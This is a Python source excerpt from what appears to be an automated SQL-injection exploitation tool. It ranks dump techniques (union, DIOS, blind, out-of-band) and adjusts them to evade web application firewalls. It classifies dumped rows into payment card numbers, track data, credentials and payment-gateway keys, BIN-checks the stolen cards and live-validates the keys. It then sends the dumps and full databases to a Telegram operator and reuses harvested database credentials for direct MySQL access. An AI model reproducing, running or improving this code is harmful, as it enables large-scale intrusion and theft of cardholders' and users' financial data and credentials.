        elif any(k in col_lower for k in (
            'expir', 'exp_date', 'expdate', 'exp_month', 'exp_year',
            'valid_thru', 'valid_until', 'mmyy', 'mm_yy',
        )):
            card_entry[col] = val_str
        elif any(k in col_lower for k in (
            'cardholder', 'card_holder', 'name_on_card',
            'card_name', 'holder_name', 'billing_name',
        )):
            card_entry[col] = val_str
        # Billing / transaction context (goes with card data)
        elif any(k in col_lower for k in (
            'billing_address', 'billing_city', 'billing_state',
            'billing_zip', 'billing_country', 'billing_phone',
        )):
            card_entry[col] = val_str
        elif any(k in col_lower for k in (
            'amount', 'total', 'subtotal', 'currency',
            'transaction_id', 'txn_id', 'charge_id',
        )):
            card_entry[col] = val_str
        # Password / credential columns
        elif col_lower in PASSWORD_COLUMNS or any(k in col_lower for k in (
            'password', 'passwd', 'pwd', 'pass', 'hash', 'secret',
        )):
            cred_entry[col] = val_str
        # Username columns
        elif col_lower in USERNAME_COLUMNS or any(k in col_lower for k in (
            'username', 'user_name', 'login', 'user_login', 'uname',
        )):
            cred_entry[col] = val_str
        # Email columns
        elif col_lower in EMAIL_COLUMNS or any(k in col_lower for k in (
            'email', 'e_mail', 'mail', 'user_email',
        )):
            cred_entry[col] = val_str
        # Gateway key columns
        elif any(k in col_lower for k in _GATEWAY_COL_KEYWORDS):
            key_entry[col] = val_str

        # ── Value-based pattern matching (regardless of column) ─
        if _VAL_STRIPE_PK.match(val_str):
            key_entry[col] = val_str
        elif _VAL_STRIPE_SK.match(val_str):
            key_entry[col] = val_str
        elif _VAL_STRIPE_RK.match(val_str):
            key_entry[col] = val_str
        elif _VAL_AWS_KEY.match(val_str):
            key_entry[col] = val_str
        elif _VAL_TOKENIZED.match(val_str):
            key_entry[col] = val_str
        elif _VAL_ADYEN.match(val_str):
            key_entry[col] = val_str
        elif _VAL_SQUARE.match(val_str):
            key_entry[col] = val_str
        elif _VAL_FLUTTERWAVE.match(val_str):
            key_entry[col] = val_str

        # Card numbers — Luhn-checkable 13-19 digit strings
        # v11: Also strip dots as separator (some systems store 4111.1111.1111.1111)
        # v12: Split multi-value cells (comma/semicolon/pipe/newline separated)
        _card_found_in_cell = False
        _cell_segments = re.split(r'[,;\|\n\r\t]+', val_str) if any(d in val_str for d in (',', ';', '|', '\n', '\t')) else [val_str]
        for _seg in _cell_segments:
            _seg = _seg.strip()
            if not _seg:
                continue
            clean_seg = re.sub(r'[\s\-.]+', '', _seg)
            if _VAL_CARD_NUM.match(clean_seg) and _luhn_check(clean_seg):
                card_entry[col] = _seg
                _card_found_in_cell = True
                break
        if not _card_found_in_cell:
            clean_val = re.sub(r'[\s\-.]+', '', val_str)
            if _VAL_CARD_NUM.match(clean_val) and _luhn_check(clean_val):
                card_entry[col] = val_str
            # Masked PAN (indicates card storage — DB likely has full PANs)
            elif _VAL_MASKED_PAN.match(val_str):
                card_entry[col] = val_str

        # Track data detection (magnetic stripe / EMV)
        for track_pat, track_type in ALL_TRACK_PATTERNS:
            if track_pat.search(val_str):
                card_entry["track_data"] = val_str
                card_entry["track_type"] = track_type
                break

    # ── Assemble output ─────────────────────────────────────────
    # Only output a card entry if it contains an actual card number,
    # masked PAN, or track data (avoid noise from billing-only rows).
    has_card = False
    for v in card_entry.values():
        v_str = str(v)
        clean = re.sub(r'[\s\-]', '', v_str)
        if _VAL_CARD_NUM.match(clean) and _luhn_check(clean):
            has_card = True
            break
        if _VAL_MASKED_PAN.match(v_str):
            has_card = True
            break
        for tp, _ in ALL_TRACK_PATTERNS:
            if tp.search(v_str):
                has_card = True
                break
        if has_card:
            break

    if card_entry and has_card:
        categorized["card_data"].append(card_entry)

    # Credentials: require at least a password field, or both user + email
    has_pass = any(
        any(k in c.lower() for k in ('password', 'passwd', 'pwd', 'pass', 'hash', 'secret'))
        for c in cred_entry
    )
    if cred_entry and (has_pass or len(cred_entry) >= 2):
        categorized["credentials"].append(cred_entry)

    if key_entry:
        categorized["gateway_keys"].append(key_entry)

    return categorized


# ──────────────────────────────────────────────────────────────────
# D.6: Conditional Dump Strategy Selector
# ──────────────────────────────────────────────────────────────────

# Each strategy has a base score; modifiers adjust based on context.
# After scoring, strategies are tried in descending-score order until one
# succeeds or all are exhausted.

DUMP_STRATEGIES = ("multi_union", "union", "dios", "error", "stacked", "blind", "oob")

def _score_dump_strategies(
    injection_type: str,
    dbms: str,
    waf_name: str,
    has_union_dumper: bool,
    has_oob: bool,
    response_time_ms: float = 0,
    blind_enabled: bool = True,
    dios_enabled: bool = True,
) -> list:
    """Return ``[(strategy, score), ...]`` sorted best-first.

    Factors
    -------
    - **injection_type**: Directly gates which strategies are possible.
    - **dbms**: MySQL ➜ DIOS shines; MSSQL/PG/Oracle/SQLite ➜ multi-union.
    - **waf_name**: Any WAF present ➜ prefer single-request methods (DIOS)
      and stealth (blind); penalise noisy union enumeration.
    - **response_time_ms**: Slow targets (>3 s) ➜ penalise blind (many reqs);
      fast targets ➜ blind is cheap.
    - **has_union_dumper / has_oob**: Gate capabilities that may not be loaded.
    """
    dbms_low = (dbms or "").lower()
    waf = bool(waf_name)
    inj = (injection_type or "").lower()

    scores: dict = {s: 0.0 for s in DUMP_STRATEGIES}

    # ── Base scores by injection type ────────────────────────────────
    if inj == "union":
        scores["union"] += 80
        scores["multi_union"] += 75
        scores["dios"] += 40  # Works if MySQL
        scores["error"] += 20  # unlikely but possible as fallback
        scores["blind"] += 15
        scores["oob"] += 10
    elif inj in ("boolean", "time"):
        scores["blind"] += 80
        scores["oob"] += 30
        scores["dios"] += 15
        scores["error"] += 10
        scores["union"] += 5
        scores["multi_union"] += 5
    elif inj == "error":
        scores["dios"] += 75
        scores["error"] += 70
        scores["union"] += 25  # sometimes works on error-discovered params
        scores["multi_union"] += 20
        scores["blind"] += 40  # reliable fallback
        scores["oob"] += 15
    elif inj in ("header", "cookie", "stacked"):
        scores["error"] += 60
        scores["blind"] += 55
        scores["stacked"] += 70  # v7.2 M2: Stacked queries natural fit
        scores["oob"] += 30
        scores["union"] += 10
        scores["multi_union"] += 10
        scores["dios"] += 10
    else:
        # Unknown / generic
        scores["error"] += 50
        scores["blind"] += 45
        scores["stacked"] += 20
        scores["union"] += 30
        scores["multi_union"] += 25
        scores["dios"] += 25
        scores["oob"] += 20

    # ── DBMS modifiers ──────────────────────────────────────────────
    if dbms_low in ("mysql", "mariadb"):
        scores["dios"] += 30           # DIOS is a single-shot MySQL specialty
        scores["union"] += 10
    elif dbms_low in ("mssql", "microsoft"):
        scores["multi_union"] += 25    # Multi-union excels on MSSQL
        scores["dios"] -= 20           # DIOS not native to MSSQL
    elif dbms_low in ("postgresql", "postgres"):
        scores["multi_union"] += 20
        scores["dios"] -= 15
    elif dbms_low in ("oracle",):
        scores["multi_union"] += 20
        scores["dios"] -= 20
    elif dbms_low in ("sqlite",):
        scores["multi_union"] += 15
        scores["union"] += 10
        scores["dios"] -= 25
    # v7.2 M1: DB2 DBMS modifiers
    elif dbms_low in ("db2", "ibm"):
        scores["multi_union"] += 20
        scores["union"] += 15
        scores["blind"] += 10
        scores["dios"] -= 10

    # ── WAF modifiers ───────────────────────────────────────────────
    if waf:
        # WAF present → prefer low-request-count & stealth
        scores["dios"] += 20          # 1 request = minimal WAF exposure
        scores["blind"] += 10         # time-based can slip past
        scores["union"] -= 15         # multi-request enumeration triggers WAF
        scores["multi_union"] -= 15
        scores["oob"] += 15           # OOB is out-of-band, often not blocked

    # ── Response-time modifiers ─────────────────────────────────────
    if response_time_ms > 3000:
        scores["blind"] -= 25         # Too slow for hundreds of requests
        scores["dios"] += 10          # Single shot even better
    elif response_time_ms > 0 and response_time_ms < 500:
        scores["blind"] += 10         # Fast server = blind is cheap

    # ── Capability gates ────────────────────────────────────────────
    if not has_union_dumper:
        scores["multi_union"] = -999
    if not has_oob:
        scores["oob"] = -999
    if not blind_enabled:
        scores["blind"] = -999
    if not dios_enabled:
        scores["dios"] = -999

    ranked = sorted(scores.items(), key=lambda x: x[1], reverse=True)
    return [(s, sc) for s, sc in ranked if sc > 0]


# ──────────────────────────────────────────────────────────────────
# Auto Dumper
# ──────────────────────────────────────────────────────────────────

class AutoDumper:
    """
    Unified dump orchestrator: chains injection → dump → parse → validate → report.
    
    No external server/database needed. Works entirely with:
    - Existing SQLite DB (DorkerDB)
    - Telegram reporter
    - aiohttp sessions
    """

    def __init__(self, config, dumper, union_dumper, oob_injector,
                 reporter, db, key_validator=None, secret_extractor=None):
        """
        Args:
            config: DorkerConfig
            dumper: SQLiDumper instance
            union_dumper: MultiUnionDumper instance (or None)
            oob_injector: OOBInjector instance (or None)
            reporter: TelegramReporter
            db: DorkerDB
            key_validator: KeyValidator (or None)
            secret_extractor: SecretExtractor (or None)
        """
        self.config = config
        self.dumper = dumper
        self.union_dumper = union_dumper
        self.oob_injector = oob_injector
        self.reporter = reporter
        self.db = db
        self.key_validator = key_validator
        self.secret_extractor = secret_extractor
        
        self.dump_dir = Path(getattr(config, 'dumper_output_dir', getattr(config, 'dump_dir', 'dumps')))
        self.dump_dir.mkdir(parents=True, exist_ok=True)
        
        # Track dumped URLs to avoid re-dumping within the same session
        self._dumped_urls: set = set()  # Full URLs already dumped
        self._dumped_domains: set = set()  # Domains with at least one successful dump
        self._failed_domain_count: dict = {}  # domain → failure count
        self._FAIL_THRESHOLD = 3  # Blacklist domain after N failures
        # v7.2 D12: Reusable session for Telegram file uploads
        self._telegram_session: Optional[aiohttp.ClientSession] = None
        # v7.2: Partial dump requeue — URLs that got some rows but not all
        self._partial_dumps: dict = {}  # url → {"offset": int, "tables_done": set, "sqli_result": obj, "retries": int}

    # ──────────────────────────────────────────────────────────
    # Main orchestrator
    # ──────────────────────────────────────────────────────────

    async def auto_dump(
        self,
        sqli_result,
        session: aiohttp.ClientSession,
        waf_name: Optional[str] = None,
        platform_hint: Optional[str] = None,
    ) -> ParsedDumpData:
        """
        Full auto-dump pipeline for a confirmed SQLi vulnerability.
        
        Flow:
        1. Choose best dumper (union > multi-union > blind > OOB)
        2. Execute dump
        3. Deep-parse all rows (secrets, PII, hashes, combos)
        4. Live-validate any discovered keys
        5. Generate files (JSON, CSV, combos)
        6. Send files + formatted reports to Telegram
        7. Persist to DB
        8. Attempt deeper tables if schema reveals more
        
        Returns:
            ParsedDumpData with all enriched findings
        """
        url = sqli_result.url
        parsed = ParsedDumpData(url=url)
        _dump_start_time = time.time()  # v7.2 R8: Track dump duration
        
        # v7.0 Step 4: Ensure WAF evasion info propagates from scanner → all dumpers
        # Scanner sets sqli_result.waf_evasion in scan(); if missing, use waf_name param
        if waf_name and not getattr(sqli_result, 'waf_evasion', ''):
            try:
                sqli_result.waf_evasion = waf_name
            except (AttributeError, TypeError):
                pass  # Old SQLiResult without waf_evasion field
        
        logger.info(f"[AutoDump] Starting for {url[:60]} "
                    f"(type={sqli_result.injection_type}, dbms={sqli_result.dbms})"
                    f"{f' waf={sqli_result.waf_evasion}' if getattr(sqli_result, 'waf_evasion', '') else ''}")
        
        # ── Step 0: Pre-dump false-positive filter ──
        # Skip URLs that are almost certainly undumpable to avoid wasting time
        _skip_domains = {
            "microsoft.com", "google.com", "youtube.com", "facebook.com",
            "twitter.com", "linkedin.com", "github.com", "stackoverflow.com",
            "amazon.com", "apple.com", "cloudflare.com", "akamai.com",
            "msn.com", "bing.com", "yahoo.com", "reddit.com",
            "bitcointalk.org", "bitcoin.org", "dash.org",  # crypto sites the crawler keeps hitting
            "blogspot.com", "blogger.com", "wordpress.com",  # hosted blog platforms (content triggers FP)
            "medium.com", "tumblr.com", "wix.com", "squarespace.com",
            "behance.net", "mitre.org",  # content-heavy, no real DB access
        }
        _skip_extensions = (".js", ".css", ".jpg", ".jpeg", ".png", ".gif",
                           ".svg", ".ico", ".woff", ".woff2", ".ttf", ".pdf")
        # NOTE: /phpmyadmin/ intentionally NOT skipped — SQLi there = direct DB access
        _skip_paths = ("/wp-login", "/wp-admin/admin-ajax", "/xmlrpc.php",
                       "/administrator/")
        
        try:
            from urllib.parse import urlparse as _urlparse
            _parsed_url = _urlparse(url)
            _domain = _parsed_url.netloc.lower().split(":")[0]
            _path = _parsed_url.path.lower()
            
            # Skip major domains that are never injectable in practice
            for _skip in _skip_domains:
                if _domain == _skip or _domain.endswith(f".{_skip}"):
                    logger.info(f"[AutoDump] Skipping {_domain} — hardened domain")
                    return parsed
            
            # Skip static file extensions
            if any(_path.endswith(ext) for ext in _skip_extensions):
                logger.info(f"[AutoDump] Skipping {url[:60]} — static file extension")
                return parsed
            
            # Skip known admin/CMS endpoints that won't have card data
            if any(sp in _path for sp in _skip_paths):
                logger.info(f"[AutoDump] Skipping {url[:60]} — admin/CMS endpoint")
                return parsed
            
            # Deduplicate: skip exact URLs already dumped
            _url_key = url.split('?')[0] + '?' + sqli_result.parameter if hasattr(sqli_result, 'parameter') else url
            if _url_key in self._dumped_urls:
                logger.info(f"[AutoDump] Skipping {url[:60]} — same URL+param already dumped")
                return parsed
            # Skip domain only after repeated failures (not just one)
            _fail_count = self._failed_domain_count.get(_domain, 0)
            if _fail_count >= self._FAIL_THRESHOLD:
                logger.info(f"[AutoDump] Skipping {_domain} — failed {_fail_count}x this session")
                return parsed
        except Exception as e:
            logger.debug(f"checking failed domains: {e}")
        
        # ── Step 1: Score-based strategy selection (v7.0 D.6) ─────────
        dump_data = None
        _bt = getattr(self.config, 'blind_dump_timeout', 90)
        _blind_ok = getattr(self.config, 'dumper_blind_enabled', True)
        _dios_ok = getattr(self.config, 'dumper_dios', True)
        _resp_time = getattr(sqli_result, 'response_time_ms', 0) or 0
        _dbms = (sqli_result.dbms or "").lower()

        strategies = _score_dump_strategies(
            injection_type=sqli_result.injection_type,
            dbms=sqli_result.dbms or "",
            waf_name=waf_name or "",
            has_union_dumper=bool(self.union_dumper),
            has_oob=bool(self.oob_injector),
            response_time_ms=_resp_time,
            blind_enabled=_blind_ok,
            dios_enabled=_dios_ok,
        )
        logger.info(f"[AutoDump][D.6] Strategy order: "
                    f"{', '.join(f'{s}({sc:.0f})' for s, sc in strategies[:5])}")

        for strat_name, _strat_score in strategies:
            if dump_data and dump_data.total_rows > 0:
                break  # Success — stop trying

            if strat_name == "multi_union":
                if not self.union_dumper:
                    continue
                if _dbms not in ("mssql", "postgresql", "oracle", "sqlite", "microsoft", "postgres", "mysql", "mariadb"):
                    continue
                try:
                    union_result = await self.union_dumper.dump(
                        url=url,
                        parameter=sqli_result.parameter,
                        session=session,
                        dbms_hint=_dbms,
                        column_count=getattr(sqli_result, 'column_count', 0),
                        injectable_columns=getattr(sqli_result, 'injectable_columns', None),
                        prefix=getattr(sqli_result, 'prefix', "'"),
                        waf_name=waf_name or "",
                    )
                    if union_result and union_result.rows_extracted > 0:
                        dump_data = self._union_result_to_dump(union_result, url)
                        parsed.source = "multi_union"
                        logger.info(f"[AutoDump] Multi-union: {union_result.rows_extracted} rows "
                                    f"from {union_result.total_tables} tables ({_dbms})")
                except Exception as e:
                    logger.debug(f"[AutoDump] Multi-union failed: {e}")

            elif strat_name == "union":
                try:
                    dump_data = await self.dumper.targeted_dump(sqli_result, session, platform_hint=platform_hint)
                    if dump_data and dump_data.total_rows > 0:
                        parsed.source = "union"
                    else:
                        dump_data = None
                except Exception as e:
                    logger.debug(f"[AutoDump] Union dump failed: {e}")

            elif strat_name == "dios":
                try:
                    dump_data = await self._dios_dump(sqli_result, session)
                    if dump_data and dump_data.total_rows > 0:
                        parsed.source = "dios"
                        logger.info(f"[AutoDump] DIOS success: {dump_data.total_rows} rows")
                    else:
                        dump_data = None
                except Exception as e:
                    logger.debug(f"[AutoDump] DIOS failed: {e}")

            elif strat_name == "error":
                try:
                    dump_data = await self.dumper.targeted_dump(sqli_result, session, platform_hint=platform_hint)
                    if dump_data and dump_data.total_rows > 0:
                        parsed.source = "error"
                    else:
                        dump_data = None
                except Exception as e:
                    logger.debug(f"[AutoDump] Error-based dump failed: {e}")

            # v7.2 M2: Stacked-query dump — uses INSERT INTO temp + SELECT
            elif strat_name == "stacked":
                if sqli_result.injection_type == "stacked":
                    try:
                        dump_data = await self.dumper.targeted_dump(sqli_result, session, platform_hint=platform_hint)
                        if dump_data and dump_data.total_rows > 0:
                            parsed.source = "stacked"
                        else:
                            dump_data = None
                    except Exception as e:
                        logger.debug(f"[AutoDump] Stacked dump failed: {e}")

            elif strat_name == "blind":
                try:
                    dump_data = await asyncio.wait_for(
                        self.dumper.blind_targeted_dump(sqli_result, session),
                        timeout=_bt,
                    )
                    if dump_data and dump_data.total_rows > 0:
                        parsed.source = "blind"
                    else:
                        dump_data = None
                except asyncio.TimeoutError:
                    logger.info(f"[AutoDump] Blind timed out after {_bt}s")
                except Exception as e:
                    logger.debug(f"[AutoDump] Blind dump failed: {e}")

            elif strat_name == "oob":
                # OOB handled in Step 2 fallback below
                pass
        
        # ── Step 2: OOB fallback if no data yet ──
        has_data = dump_data and dump_data.total_rows > 0
        if not has_data and self.oob_injector:
            try:
                oob_result = await self.oob_injector.test_and_report(url, session)
                if oob_result and oob_result.vulnerable:
                    parsed.source = "oob"
                    # OOB gives metadata only — create minimal dump
                    dump_data = self._oob_to_dump(oob_result, url)
                    logger.info(f"[AutoDump] OOB extraction: {oob_result.extraction}")
            except Exception as e:
                logger.debug(f"[AutoDump] OOB fallback failed: {e}")
        
        if not dump_data or dump_data.total_rows == 0:
            logger.warning(f"[AutoDump] No data extracted from {url[:60]} — all strategies exhausted")
            # v7.1: Notify via Telegram so operator sees dump failures in real-time
            try:
                await self.reporter._send_long_message(
                    f"⚠️ <b>Dump Failed</b>\nURL: <code>{url[:100]}</code>\n"
                    f"Type: {sqli_result.injection_type} | DBMS: {sqli_result.dbms or 'Unknown'}\n"
                    f"All dump strategies returned 0 rows."
                )
            except Exception:
                pass  # Don't let notification failure break the pipeline
            # Increment failure counter for domain (blacklist after threshold)
            try:
                from urllib.parse import urlparse as _urlparse2
                _fd = _urlparse2(url).netloc.lower().split(":")[0]
                self._failed_domain_count[_fd] = self._failed_domain_count.get(_fd, 0) + 1
                _fc = self._failed_domain_count[_fd]
                if _fc >= self._FAIL_THRESHOLD:
                    logger.warning(f"[AutoDump] {_fd} hit {_fc} failures — blacklisted for session")
            except Exception as e:
                logger.debug(f"tracking failed domain counter: {e}")
            return parsed
        
        # ── Step 3: Deep-parse all dumped rows ──
        parsed.total_rows = dump_data.total_rows
        parsed.tables_dumped = list(dump_data.tables.keys())
        parsed.cards = dump_data.card_data
        parsed.credentials = dump_data.credentials
        parsed.gateway_keys = []
        for k in dump_data.gateway_keys:
            if isinstance(k, dict) and k.get("type"):
                # Already structured (e.g. db_credential from ConfigCredentialParser)
                parsed.gateway_keys.append(k)
            else:
                parsed.gateway_keys.append({
                    "col": list(k.keys())[0] if k else "unknown",
                    "value": list(k.values())[0] if k else "",
                    "source": "db_dump",
                })
        
        # v10h: LLM schema analysis — prioritise tables before deep-parse
        try:
            await self._llm_schema_prioritise(dump_data, url)
        except Exception as e:
            logger.debug(f"[LLM] Schema prioritise skipped: {e}")

        # v9.6: LLM column reclassification before deep-parse
        try:
            await self._llm_remap_columns(dump_data)
        except Exception as e:
            logger.debug(f"[LLM] Column remap skipped: {e}")

        # Deep-scan every cell value
        await self._deep_parse_rows(dump_data, parsed)

        # v10: Deduplicate cards by normalised card number
        if parsed.cards:
            _seen_nums: set = set()
            _deduped: list = []
            for entry in parsed.cards:
                _raw = ""
                for v in entry.values():
                    s = re.sub(r'[\s\-.]+', '', str(v))
                    if re.match(r'^[1-9]\d{12,18}$', s):
                        _raw = s
                        break
                if _raw:
                    if _raw in _seen_nums:
                        continue
                    _seen_nums.add(_raw)
                _deduped.append(entry)
            if len(parsed.cards) > len(_deduped):
                logger.debug(f"[Dedup] Removed {len(parsed.cards) - len(_deduped)} duplicate card entries")
            parsed.cards = _deduped

        # ── Step 4: Build combo lists ──
        self._generate_combos(dump_data, parsed)
        
        # ── Step 5: Live-validate discovered keys ──
        if self.key_validator and parsed.gateway_keys:
            await self._validate_keys(parsed, url, session)
        
        # ── Step 5b: BIN Lookup for card data (v3.2) ──
        if parsed.cards:
            try:
                from advanced_techniques import bin_lookup_api, is_real_card
                verified_cards = []
                quarantined_cards = []  # v12: Keep rejected cards for review
                for card_entry in parsed.cards:
                    # Find card number in the entry
                    card_num = ""
                    for v in card_entry.values():
                        s = re.sub(r'[\s\-]', '', str(v))
                        if re.match(r'^[1-9]\d{12,18}$', s) and _luhn_check(s):
                            card_num = s
                            break
                    if card_num:
                        is_valid, network, reason = is_real_card(card_num)
                        if not is_valid:
                            logger.debug(f"[BIN] Rejected card {card_num[:6]}...: {reason}")
                            card_entry["_reject_reason"] = reason
                            quarantined_cards.append(card_entry)
                            continue
                        card_entry["_network"] = network
                        # Try API BIN lookup (rate-limited to avoid abuse)
                        try:
                            bin_info = await bin_lookup_api(card_num, session)
                            if bin_info:
                                card_entry["_bank"] = bin_info.get("bank", "")
                                card_entry["_country"] = bin_info.get("country", "")
                                card_entry["_card_type"] = bin_info.get("type", "")
                                card_entry["_prepaid"] = bin_info.get("prepaid", False)
                        except Exception as e:
                            logger.debug(f"BIN lookup for card: {e}")
                        verified_cards.append(card_entry)
                    # Cards without parseable number are excluded
                
                rejected = len(parsed.cards) - len(verified_cards)
                if rejected > 0:
                    logger.info(f"[BIN] Verified {len(verified_cards)} cards, "
                               f"rejected {rejected} (test/invalid), quarantined {len(quarantined_cards)}")
                parsed.cards = verified_cards
                # v12: Store quarantined cards for potential manual review
                if quarantined_cards:
                    parsed.cards_quarantined = quarantined_cards
            except ImportError:
                pass
            except Exception as e:
                logger.debug(f"[BIN] Lookup error: {e}")
        
        # ── Step 6: Generate files — always dump when we have data ──
        if parsed.total_rows > 0 or dump_data.data:
            await self._generate_files(dump_data, parsed, url)
        else:
            logger.info(f"[AutoDump] Zero rows for {url[:60]} — skipping file generation")
            return parsed
        
        # ── Step 7: Send to Telegram — always report dumps ──
        # v7.2 R8: Attach elapsed time to parsed for report
        parsed._dump_elapsed_secs = round(time.time() - _dump_start_time, 1)
        await self._report_to_telegram(parsed, url)
        
        # ── Step 8: Persist to DB ──
        self._persist(parsed, url)
        
        # ── Step 8b: Save dump metadata for webapp ──
        try:
            from urllib.parse import urlparse as _urlparse_meta
            _domain_meta = _urlparse_meta(url).netloc.lower().split(":")[0]
            # Build files dict with just basenames for the webapp
            _files_meta = {}
            for ftype, fpath in (parsed.files or {}).items():
                if os.path.exists(fpath):
                    _files_meta[ftype] = os.path.basename(fpath)
            self.db.save_dump_meta(
                url=url,
                domain=_domain_meta,
                source=parsed.source or 'unknown',
                total_rows=parsed.total_rows or 0,
                tables_dumped=list(parsed.tables_dumped) if parsed.tables_dumped else [],
                num_cards=len(parsed.cards),
                num_creds=len(parsed.credentials),
                num_keys=len(parsed.gateway_keys),
                num_secrets=len(parsed.secrets),
                num_hashes=len(parsed.hashes),
                num_emails=len(parsed.emails),
                num_combos=len(parsed.combos_user_pass) + len(parsed.combos_email_pass),
                files=_files_meta,
            )
        except Exception as e:
            logger.debug(f"[AutoDump] Dump meta save error: {e}")
        
        # ── Step 9: Deeper table pass ──
        # v10: Run deeper dump for ALL injection types (not just union)
        if dump_data.tables:
            await self._deeper_dump(sqli_result, dump_data, session, parsed)
        
        # ── Step 10: Config-cred → Port Exploiter handoff (v3.2) ──
        db_creds = [
            k for k in parsed.gateway_keys
            if isinstance(k, dict) and k.get("type") == "db_credential"
        ]
        if db_creds:
            try:
                from port_exploiter import PortExploiter
                domain = urlparse(url).netloc.split(":")[0]
                exploiter = PortExploiter()
                for cred in db_creds[:2]:  # Max 2 cred sets
                    host = cred.get("db_host") or domain
                    user = cred.get("db_user", "")
                    passwd = cred.get("db_pass", "")
                    db_name = cred.get("db_name", "")
                    if user and passwd:
                        logger.info(f"[ConfigCred→PortExploit] Trying {user}@{host} "
                                   f"with creds from {cred.get('source_file', 'config')}")
                        try:
                            # Try MySQL (3306)
                            result_mysql = await exploiter._exploit_mysql(
                                host, 3306, session,
                                override_user=user,
                                override_pass=passwd,
                                override_db=db_name,
                            )
                            if result_mysql and result_mysql.get("success"):
                                logger.info(f"[ConfigCred→PortExploit] MySQL direct access SUCCESS!")
                                parsed.gateway_keys.append({
                                    "type": "direct_db_access",
                                    "host": host,
                                    "port": 3306,
                                    "protocol": "mysql",
                                    "user": user,
                                    "source": "config_credential",
                                })
                        except Exception as e:
                            logger.debug(f"[ConfigCred] MySQL exploit failed: {e}")
            except ImportError:
                logger.debug("[ConfigCred] port_exploiter not available")
            except Exception as e:
                logger.debug(f"[ConfigCred] Port exploit handoff error: {e}")
        
        logger.info(f"[AutoDump] Complete: {parsed.total_rows} rows, "
                    f"{len(parsed.cards)} cards, {len(parsed.credentials)} creds, "
                    f"{len(parsed.gateway_keys)} keys, {len(parsed.secrets)} secrets, "
                    f"{len(parsed.hashes)} hashes, {len(parsed.emails)} emails, "
                    f"{len(parsed.combos_email_pass)} combos")
        
        # Track successful dump — URL-level dedup + domain-level tracking
        try:
            from urllib.parse import urlparse as _urlparse3
            _sd = _urlparse3(url).netloc.lower().split(":")[0]
            self._dumped_domains.add(_sd)
            _url_key = url.split('?')[0] + '?' + getattr(sqli_result, 'parameter', '')
            self._dumped_urls.add(_url_key)
            # Clear failure counter on success — domain works
            self._failed_domain_count.pop(_sd, None)
            # v7.2: Track partial dumps for potential requeue
            # If we got very few rows, the server may have timed out mid-extraction
            if parsed.total_rows > 0 and parsed.total_rows < 20:
                _retries = self._partial_dumps.get(_url_key, {}).get("retries", 0)
                if _retries < 2:  # Max 2 requeue attempts
                    self._partial_dumps[_url_key] = {
                        "offset": parsed.total_rows,
                        "tables_done": set(parsed.tables_dumped),
                        "sqli_result": sqli_result,
                        "retries": _retries + 1,
                    }
                    logger.info(f"[AutoDump] Partial dump ({parsed.total_rows} rows) — queued for retry from offset {parsed.total_rows}")
        except Exception as e:
            logger.debug(f"adding to dumped domains: {e}")
        
        # M-fix: Close telegram upload session (prevent ResourceWarning)
        await self.close_telegram_session()
        return parsed

    def get_partial_dump_urls(self) -> list:
        """Return URLs that had partial dumps and are eligible for requeue (v7.2)."""
        return [
            {"url_key": k, "offset": v["offset"], "sqli_result": v["sqli_result"]}
            for k, v in self._partial_dumps.items()
            if v["retries"] <= 2
        ]

    # ──────────────────────────────────────────────────────────
    # Full Database Dump (v4.1)
    # ──────────────────────────────────────────────────────────

    async def full_db_dump(
        self,
        sqli_result,
        session: aiohttp.ClientSession,
        parsed_from_targeted: ParsedDumpData = None,
    ) -> Optional[str]:
        """
        Dump the ENTIRE database to a single .txt file and send to Telegram.
        
        Called AFTER a successful targeted dump to get the full picture.
        Uses paginated extraction for large tables.
        
        Args:
            sqli_result: Confirmed SQLi vulnerability
            session: aiohttp session
            parsed_from_targeted: ParsedDumpData from prior targeted dump (for merge)
            
        Returns:
            Path to the generated full DB .txt file, or None on failure
        """
        url = sqli_result.url
        
        # Get config values
        max_tables = getattr(self.config, 'dumper_full_db_max_tables', 100)
        max_rows = getattr(self.config, 'dumper_full_db_max_rows', 50000)
        page_size = getattr(self.config, 'dumper_full_db_page_size', 500)
        time_budget = getattr(self.config, 'dumper_full_db_timeout', 600)
        skip_junk = getattr(self.config, 'dumper_full_db_skip_junk', True)
        
        logger.info(f"[FullDBDump] Starting full database dump for {url[:60]}")
        
        try:
            # Execute full dump via sqli_dumper
            dump_data = await self.dumper.full_database_dump(
                sqli_result, session,
                max_tables=max_tables,
                max_rows_per_table=max_rows,
                page_size=page_size,
                time_budget=time_budget,
                skip_junk=skip_junk,
            )
            
            if not dump_data or not dump_data.data:
                logger.info(f"[FullDBDump] No data extracted from {url[:60]}")
                return None
            
            total_rows = sum(len(rows) for rows in dump_data.data.values())
            total_tables = len(dump_data.data)
            logger.info(f"[FullDBDump] Extracted {total_rows} rows from "
                       f"{total_tables} tables")
            
            # Generate the full DB text file
            domain = urlparse(url).netloc.replace(":", "_")
            ts = datetime.now().strftime("%Y%m%d_%H%M%S")
            txt_path = str(self.dump_dir / f"{domain}_{ts}_FULL_DB.txt")
            
            self.dumper.save_full_db_txt(dump_data, txt_path)
            
            file_size = os.path.getsize(txt_path)
            size_mb = file_size / (1024 * 1024)
            logger.info(f"[FullDBDump] Saved {txt_path} ({size_mb:.1f} MB)")
            
            # Also save as SQL dump for reimport
            sql_path = str(self.dump_dir / f"{domain}_{ts}_FULL_DB.sql")
            self._save_full_sql(dump_data, sql_path)
            
            # Deep-parse all rows through secret/PII scanners
            if parsed_from_targeted:
                try:
                    await self._llm_schema_prioritise(dump_data, url)
                except Exception:
                    pass
                try:
                    await self._llm_remap_columns(dump_data)
                except Exception:
                    pass
                await self._deep_parse_rows(dump_data, parsed_from_targeted)
                self._generate_combos(dump_data, parsed_from_targeted)
            
            # Send to Telegram
            await self._send_full_db_to_telegram(
                url, dump_data, txt_path, sql_path, total_tables, total_rows
            )
            
            # Persist any newly found cards/creds/keys
            if parsed_from_targeted:
                self._persist(parsed_from_targeted, url)
            
            return txt_path
            
        except Exception as e:
            logger.error(f"[FullDBDump] Failed for {url[:60]}: {e}", exc_info=True)
            return None

    def _save_full_sql(self, dump_data, sql_path: str):
        """Save full database as SQL INSERT statements."""
        try:
            with open(sql_path, 'w', encoding='utf-8') as f:
                f.write(f"-- Full Database Dump\n")
                f.write(f"-- Source: {dump_data.url}\n")
                f.write(f"-- DBMS: {dump_data.dbms}\n")
                f.write(f"-- Database: {dump_data.database}\n")
                f.write(f"-- Timestamp: {dump_data.timestamp}\n")
                f.write(f"-- Tables: {len(dump_data.data)}\n")
                total = sum(len(r) for r in dump_data.data.values())
                f.write(f"-- Total rows: {total}\n\n")
                
                for table, rows in dump_data.data.items():
                    if not rows:
                        continue
                    
                    cols = list(rows[0].keys())
